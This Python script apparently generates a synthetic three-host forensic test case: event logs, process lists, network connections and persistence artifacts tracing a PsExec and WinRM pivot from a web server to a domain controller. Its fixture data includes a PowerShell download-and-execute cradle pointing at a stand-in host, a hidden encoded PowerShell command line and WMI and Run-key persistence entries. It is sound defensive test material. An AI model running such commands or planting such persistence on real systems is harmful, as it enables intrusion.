"""Build a synthetic THREE-host case that tells one coherent pivot story.

This is the multi-host counterpart of make_sample_collection.py. It emits three
complete, custody-valid collection packages under examples/sample-case/ —

    web-01  entry host, a DMZ web server: a malicious download is executed, beacons
            to C2, and a local account (svc_backup) is created. Its clock is set
            wrong: it runs 1h 00m 07s ahead, and it never synchronizes.
    db-02   reached FROM web-01 at 09:30 with PsExec over SMB: a network logon (4624,
            type 3) from web-01 as svc_backup, the PSEXESVC service installed two
            seconds later (7045, and 4697 naming svc_backup as the installer), then
            the dropper started by PSEXESVC.exe. web-01 recorded the source side: an
            explicit-credential logon (4648) for svc_backup against DB-02 (cifs/DB-02)
            from C:\\Users\\Public\\PsExec.exe, and its SMB session to DB-02:445 was
            still open at collection.
    dc-01   reached FROM db-02 at 09:50 with PowerShell remoting (WinRM): a network
            logon from db-02 as svc_backup, wsmprovhost.exe a second later, the dropper
            under it, and the WinRM session db-02 -> dc-01:5985 still open. db-02's
            4648 names DC-01 with an HTTP/ SPN from powershell.exe.

    Before that, at 09:35, web-01 tried PsExec against DC-01 directly. DC-01 records
    nothing (the DMZ cannot reach the domain controller), so the case lists it as a
    source-side lead, not a pivot.

Three threads stitch the hosts together for cross-host correlation:
  * shared C2  203.0.113.45         (RFC 5737 documentation range)
  * reused account  svc_backup
  * identical dropper SHA-1  A94A8FE5CCB19BA61C4C0873D391E987982FBBD3

Clocks: each manifest carries the offset the collector measured against the
collecting workstation over WinRM (OPS-WS-04). web-01's times are written the way its
own clock wrote them (an hour and seven seconds ahead); the analyzer corrects them.

Every address/host is RFC 5737 / RFC 2606 reserved-for-documentation. The
committed packages are byte-exact and hash-correct (see manifest.json each).

Run:  python examples/make_sample_case.py
"""

import hashlib
import json
from datetime import datetime, timedelta
from pathlib import Path

OUT = Path(__file__).resolve().parent / "sample-case"

C2 = "203.0.113.45"          # RFC 5737 TEST-NET-3
ACCOUNT = "svc_backup"       # reused across the pivot chain
DROPPER_SHA1 = "A94A8FE5CCB19BA61C4C0873D391E987982FBBD3"  # identical on all hosts
DROPPER = "C:\\Users\\Public\\svchost.exe"
PSEXEC = "C:\\Users\\Public\\PsExec.exe"
POWERSHELL = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
REFERENCE = "OPS-WS-04 (collector workstation)"

# host -> internal IP (each host's own address; a remote logon's src_ip points here)
HOST_IP = {"WEB-01": "192.0.2.11", "DB-02": "192.0.2.12", "DC-01": "192.0.2.13"}

# How far each host's clock was from the reference when it recorded these events,
# in whole seconds as its event log would show them, and what the collector measured.
SKEW = {"WEB-01": 3607, "DB-02": 0, "DC-01": 0}
CLOCK = {
    "WEB-01": {"offset_seconds": 3607.012, "uncertainty_seconds": 0.018,
               "time_source": "Local CMOS Clock", "last_sync": "unspecified"},
    "DB-02": {"offset_seconds": 0.004, "uncertainty_seconds": 0.011,
              "time_source": "DC-01.corp.example", "last_sync": "5/2/2026 10:12:44 AM"},
    "DC-01": {"offset_seconds": -0.002, "uncertainty_seconds": 0.009,
              "time_source": "ntp.example.net", "last_sync": "5/2/2026 10:01:03 AM"},
}


def at(host: str, true_time: str) -> str:
    """The time as `host`'s own clock recorded it (true time + its skew)."""
    if not true_time or not SKEW[host]:
        return true_time
    t = datetime.strptime(true_time, "%Y-%m-%dT%H:%M:%SZ") + timedelta(seconds=SKEW[host])
    return t.strftime("%Y-%m-%dT%H:%M:%SZ")


def _e(ts, eid, host, detail, **kw):
    base = {"ts": at(host, ts), "event_id": eid, "channel": "Security", "computer": host,
            "user": "", "process": "", "parent_process": "", "cmdline": "",
            "dst_ip": "", "detail": detail,
            "logon_type": "", "src_ip": "", "src_host": "",
            "subject_user": "", "target_host": "", "target_info": "",
            "net_address": "", "service_name": ""}
    base.update(kw)
    return base


def _logon(ts, host, src_host, account, logon_type="3"):
    """A 4624 successful logon arriving FROM another host (the lateral move)."""
    return _e(ts, 4624, host,
              f"An account was successfully logged on: {account} "
              f"(type {logon_type}) from {src_host}",
              user=account, logon_type=logon_type,
              src_ip=HOST_IP[src_host], src_host=src_host)


def _explicit(ts, host, by, account, target, spn, image):
    """A 4648 on the SOURCE: credentials for `account` used against `target`."""
    return _e(ts, 4648, host,
              f"A logon was attempted using explicit credentials: {account} -> {target} "
              f"({spn}) by {image}",
              user=account, subject_user=by, target_host=target, target_info=spn,
              net_address=HOST_IP[target], process=image.split("\\")[-1], cmdline=image)


def _service(ts, host, eid, name, image, account="LocalSystem", installed_by=""):
    """A service install: 7045 in the System log, 4697 in the Security log."""
    label = "A new service was installed" if eid == 7045 else "A service was installed in the system"
    return _e(ts, eid, host, f"{label}: {name} ({image})",
              channel="System" if eid == 7045 else "Security",
              user=account, service_name=name, cmdline=image,
              process=image.split("\\")[-1], subject_user=installed_by)


def _clock(host):
    return {"method": "winrm-roundtrip", "reference": REFERENCE, "samples": 5,
            "measured_at": "2026-05-02T10:30:00Z", **CLOCK[host]}


# --------------------------------------------------------------------------
# web-01 — the entry host (delivery + execution, like the WEB-03 sample)
# --------------------------------------------------------------------------
def web01():
    host = "WEB-01"
    events = [
        _e("2026-05-02T09:12:00Z", 4688, host, "encoded PowerShell",
           process="powershell.exe", cmdline="powershell -nop -w hidden -enc SQBFAFgA"),
        _e("2026-05-02T09:12:05Z", 4104, host,
           "ScriptBlock: IEX (New-Object Net.WebClient).DownloadString('http://cdn.example-update.test/a')",
           channel="Microsoft-Windows-PowerShell/Operational"),
        _service("2026-05-02T09:13:00Z", host, 7045, "FakeSvc", "C:\\Windows\\Temp\\f.exe"),
        _e("2026-05-02T09:16:00Z", 4720, host, f"A user account was created: {ACCOUNT}", user=ACCOUNT),
        _e("2026-05-02T09:18:00Z", 4698, host,
           "Scheduled task created: \\Updater -> C:\\Users\\Public\\svchost.exe"),
        # the source side of the PsExec pivot into DB-02 ...
        _explicit("2026-05-02T09:29:58Z", host, "jdoe", ACCOUNT, "DB-02", "cifs/DB-02", PSEXEC),
        # ... and an attempt at the domain controller that never reached it
        _explicit("2026-05-02T09:35:10Z", host, "jdoe", ACCOUNT, "DC-01", "cifs/DC-01", PSEXEC),
        _e("2026-05-02T09:40:00Z", 1102, host, "The audit log was cleared"),
    ]
    processes = [
        {"pid": 700, "ppid": 660, "name": "explorer.exe", "path": "C:\\Windows\\explorer.exe",
         "cmdline": "explorer.exe", "user": f"{host}\\jdoe", "created": at(host, "2026-05-02T08:00:00Z"),
         "hash": ""},
        {"pid": 2104, "ppid": 700, "name": "powershell.exe", "path": POWERSHELL,
         "cmdline": "powershell -nop -w hidden -enc SQBFAFgA", "user": f"{host}\\jdoe",
         "created": at(host, "2026-05-02T09:12:00Z"), "hash": ""},
        {"pid": 3320, "ppid": 2104, "name": "svchost.exe", "path": DROPPER,
         "cmdline": DROPPER, "user": f"{host}\\jdoe", "created": at(host, "2026-05-02T09:12:30Z"),
         "hash": ""},
    ]
    network = [
        {"proto": "tcp", "local": f"{HOST_IP[host]}:50112", "remote": f"{C2}:443",
         "state": "Established", "pid": 3320, "process": "svchost.exe"},
        {"proto": "tcp", "local": f"{HOST_IP[host]}:49822", "remote": f"{HOST_IP['DB-02']}:445",
         "state": "Established", "pid": 4, "process": "System"},
    ]
    users = [
        {"name": "jdoe", "enabled": True, "last_logon": at(host, "2026-05-02T08:00:00Z"), "groups": ""},
        {"name": ACCOUNT, "enabled": True, "last_logon": "", "groups": "Administrators"},
    ]
    services = [
        {"name": "FakeSvc", "display": "Windows Update Helper", "path": "C:\\Windows\\Temp\\f.exe",
         "start": "Auto", "state": "Running", "account": "LocalSystem"},
    ]
    programs = [
        {"name": "svchost.exe", "path": DROPPER, "sha1": DROPPER_SHA1,
         "first_run": at(host, "2026-05-02T09:12:30Z")},
    ]
    registry = [
        {"hive": "HKLM", "key": "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
         "value_name": "Updater", "value_data": DROPPER, "last_write": "", "category": "run"},
    ]
    browser = [
        {"type": "download", "url": "http://cdn.example-update.test/svchost.exe", "title": "svchost.exe",
         "timestamp": at(host, "2026-05-02T09:10:00Z"),
         "target_path": "C:\\Users\\jdoe\\Downloads\\svchost.exe", "browser": "Chrome"},
    ]
    filesystem = [
        {"path": "C:\\Users\\jdoe\\Downloads\\svchost.exe", "name": "svchost.exe",
         "created": at(host, "2026-05-02T09:10:05Z"), "modified": at(host, "2026-05-02T09:10:05Z"),
         "mft_modified": at(host, "2026-05-02T09:10:05Z"), "size": 73216, "is_directory": False},
        {"path": DROPPER, "name": "svchost.exe",
         "created": at(host, "2026-05-02T09:11:50Z"), "modified": at(host, "2026-05-02T09:11:50Z"),
         "mft_modified": at(host, "2026-05-02T09:11:50Z"), "size": 73216, "is_directory": False},
    ]
    prefetch = [
        {"name": "svchost.exe", "path": DROPPER, "run_count": 3,
         "last_run": at(host, "2026-05-02T09:30:00Z"), "first_run": at(host, "2026-05-02T09:12:30Z"),
         "prefetch_file": "SVCHOST.EXE-1A2B3C4D.pf"},
    ]
    shimcache = [
        {"position": 1, "name": "svchost.exe", "path": DROPPER,
         "last_modified": at(host, "2026-05-02T09:11:50Z"), "executed": True, "sha1": DROPPER_SHA1},
    ]
    return host, {
        "events.json": events, "registry.json": registry, "processes.json": processes,
        "network.json": network, "users.json": users, "services.json": services,
        "programs.json": programs, "browser.json": browser, "filesystem.json": filesystem,
        "prefetch.json": prefetch, "shimcache.json": shimcache,
    }


# --------------------------------------------------------------------------
# db-02 — reached FROM web-01 with PsExec over SMB
# --------------------------------------------------------------------------
def db02():
    host = "DB-02"
    events = [
        _logon("2026-05-02T09:30:00Z", host, "WEB-01", ACCOUNT, logon_type="3"),
        _service("2026-05-02T09:30:02Z", host, 7045, "PSEXESVC", "%SystemRoot%\\PSEXESVC.exe",
                 installed_by=f"{host}\\{ACCOUNT}"),
        _service("2026-05-02T09:30:02Z", host, 4697, "PSEXESVC", "%SystemRoot%\\PSEXESVC.exe",
                 installed_by=ACCOUNT),
        _e("2026-05-02T09:30:03Z", 4688, host, "PsExec service started", process="PSEXESVC.exe",
           parent_process="services.exe", cmdline="C:\\Windows\\PSEXESVC.exe"),
        _e("2026-05-02T09:31:00Z", 4688, host, "dropper executed", process="svchost.exe",
           parent_process="PSEXESVC.exe", cmdline=DROPPER),
        _service("2026-05-02T09:33:00Z", host, 7045, "FakeSvc", DROPPER),
        # the source side of the WinRM pivot into DC-01
        _explicit("2026-05-02T09:49:59Z", host, ACCOUNT, ACCOUNT, "DC-01", "HTTP/DC-01", POWERSHELL),
    ]
    processes = [
        {"pid": 5210, "ppid": 5100, "name": "svchost.exe", "path": DROPPER,
         "cmdline": DROPPER, "user": f"{host}\\{ACCOUNT}", "created": "2026-05-02T09:31:00Z", "hash": ""},
        {"pid": 5400, "ppid": 5210, "name": "powershell.exe", "path": POWERSHELL,
         "cmdline": "powershell.exe -Command Invoke-Command -ComputerName DC-01 -Credential $cred "
                    "-FilePath C:\\Users\\Public\\deploy.ps1",
         "user": f"{host}\\{ACCOUNT}", "created": "2026-05-02T09:49:58Z", "hash": ""},
    ]
    network = [
        {"proto": "tcp", "local": f"{HOST_IP[host]}:51020", "remote": f"{C2}:443",
         "state": "Established", "pid": 5210, "process": "svchost.exe"},
        {"proto": "tcp", "local": f"{HOST_IP[host]}:445", "remote": f"{HOST_IP['WEB-01']}:49822",
         "state": "Established", "pid": 4, "process": "System"},
        {"proto": "tcp", "local": f"{HOST_IP[host]}:50211", "remote": f"{HOST_IP['DC-01']}:5985",
         "state": "Established", "pid": 5400, "process": "powershell.exe"},
    ]
    users = [
        {"name": "dbadmin", "enabled": True, "last_logon": "2026-05-02T07:00:00Z", "groups": ""},
        {"name": ACCOUNT, "enabled": True, "last_logon": "2026-05-02T09:30:00Z", "groups": "Administrators"},
    ]
    programs = [
        {"name": "svchost.exe", "path": DROPPER, "sha1": DROPPER_SHA1, "first_run": "2026-05-02T09:31:00Z"},
    ]
    registry = [
        {"hive": "HKLM", "key": "SYSTEM\\CurrentControlSet\\Services\\FakeSvc",
         "value_name": "ImagePath", "value_data": DROPPER, "last_write": "", "category": "service"},
    ]
    prefetch = [
        {"name": "svchost.exe", "path": DROPPER, "run_count": 1,
         "last_run": "2026-05-02T09:31:00Z", "first_run": "2026-05-02T09:31:00Z",
         "prefetch_file": "SVCHOST.EXE-2B3C4D5E.pf"},
    ]
    shimcache = [
        {"position": 1, "name": "svchost.exe", "path": DROPPER,
         "last_modified": "2026-05-02T09:30:40Z", "executed": True, "sha1": DROPPER_SHA1},
    ]
    return host, {
        "events.json": events, "registry.json": registry, "processes.json": processes,
        "network.json": network, "users.json": users, "programs.json": programs,
        "prefetch.json": prefetch, "shimcache.json": shimcache,
    }


# --------------------------------------------------------------------------
# dc-01 — reached FROM db-02 with PowerShell remoting (WinRM), plus WMI persistence
# --------------------------------------------------------------------------
def dc01():
    host = "DC-01"
    events = [
        _e("2026-05-02T06:00:00Z", 4624, host, "An account was successfully logged on: Administrator (type 2)",
           user="Administrator", logon_type="2"),
        _logon("2026-05-02T09:50:00Z", host, "DB-02", ACCOUNT, logon_type="3"),
        _e("2026-05-02T09:50:01Z", 4688, host, "WinRM plugin host started", process="wsmprovhost.exe",
           parent_process="svchost.exe", cmdline="C:\\Windows\\system32\\wsmprovhost.exe -Embedding"),
        _e("2026-05-02T09:51:00Z", 4688, host, "dropper executed", process="svchost.exe",
           parent_process="wsmprovhost.exe", cmdline=DROPPER),
        _e("2026-05-02T09:55:00Z", 4720, host, f"A user account was created: {ACCOUNT}2", user=f"{ACCOUNT}2"),
    ]
    processes = [
        {"pid": 6120, "ppid": 6000, "name": "svchost.exe", "path": DROPPER,
         "cmdline": DROPPER, "user": f"{host}\\{ACCOUNT}", "created": "2026-05-02T09:51:00Z", "hash": ""},
    ]
    network = [
        {"proto": "tcp", "local": f"{HOST_IP[host]}:52044", "remote": f"{C2}:443",
         "state": "Established", "pid": 6120, "process": "svchost.exe"},
        {"proto": "tcp", "local": f"{HOST_IP[host]}:5985", "remote": f"{HOST_IP['DB-02']}:50211",
         "state": "Established", "pid": 4, "process": "System"},
    ]
    users = [
        {"name": "Administrator", "enabled": True, "last_logon": "2026-05-02T06:00:00Z", "groups": "Administrators"},
        {"name": ACCOUNT, "enabled": True, "last_logon": "2026-05-02T09:50:00Z", "groups": "Administrators"},
    ]
    services = [
        {"name": "FakeSvc", "display": "Windows Update Helper", "path": DROPPER,
         "start": "Auto", "state": "Running", "account": "LocalSystem"},
    ]
    programs = [
        {"name": "svchost.exe", "path": DROPPER, "sha1": DROPPER_SHA1, "first_run": "2026-05-02T09:51:00Z"},
    ]
    registry = [
        {"hive": "HKLM", "key": "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
         "value_name": "Updater", "value_data": DROPPER, "last_write": "", "category": "run"},
    ]
    prefetch = [
        {"name": "svchost.exe", "path": DROPPER, "run_count": 2,
         "last_run": "2026-05-02T10:00:00Z", "first_run": "2026-05-02T09:51:00Z",
         "prefetch_file": "SVCHOST.EXE-3C4D5E6F.pf"},
    ]
    shimcache = [
        {"position": 1, "name": "svchost.exe", "path": DROPPER,
         "last_modified": "2026-05-02T09:50:40Z", "executed": True, "sha1": DROPPER_SHA1},
    ]
    wmi = [
        {"filter_name": "WinUpdateFilter", "consumer_name": "WinUpdateConsumer",
         "consumer_type": "CommandLineEventConsumer",
         "query": "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE "
                  "TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'",
         "command": DROPPER},
    ]
    return host, {
        "events.json": events, "registry.json": registry, "processes.json": processes,
        "network.json": network, "users.json": users, "services.json": services,
        "programs.json": programs, "prefetch.json": prefetch, "shimcache.json": shimcache,
        "wmi.json": wmi,
    }


def write_package(host: str, files: dict, dirname: str) -> None:
    pkg = OUT / dirname
    pkg.mkdir(parents=True, exist_ok=True)
    entries = []
    for name, data in files.items():
        path = pkg / name
        path.write_text(json.dumps(data, indent=2))
        sha = hashlib.sha256(path.read_bytes()).hexdigest().upper()
        entries.append({"name": name, "sha256": sha, "count": len(data)})
    manifest = {
        "case_id": "IR-2026-045", "operator": "T.Nelson", "collector_version": "2.2.0",
        "profile": "quick",
        "host": {"computer": host, "os": "Windows Server 2022",
                 "boot_time": at(host, "2026-05-01T22:00:00Z"), "current_user": f"{host}\\svc_backup",
                 "collected_at": at(host, "2026-05-02T10:30:00Z"),
                 "time_source": CLOCK[host]["time_source"], "last_sync": CLOCK[host]["last_sync"]},
        # the reference clock's time (the collecting workstation), not the host's
        "collected_at": "2026-05-02T10:30:00Z",
        "clock": _clock(host),
        "files": entries,
    }
    (pkg / "manifest.json").write_text(json.dumps(manifest, indent=2))


def main():
    for builder, dirname in ((web01, "web-01"), (db02, "db-02"), (dc01, "dc-01")):
        host, files = builder()
        write_package(host, files, dirname)
        print(f"wrote {dirname} ({host}) — {len(files)} artifact files")
    print(f"sample case -> {OUT}")


if __name__ == "__main__":
    main()
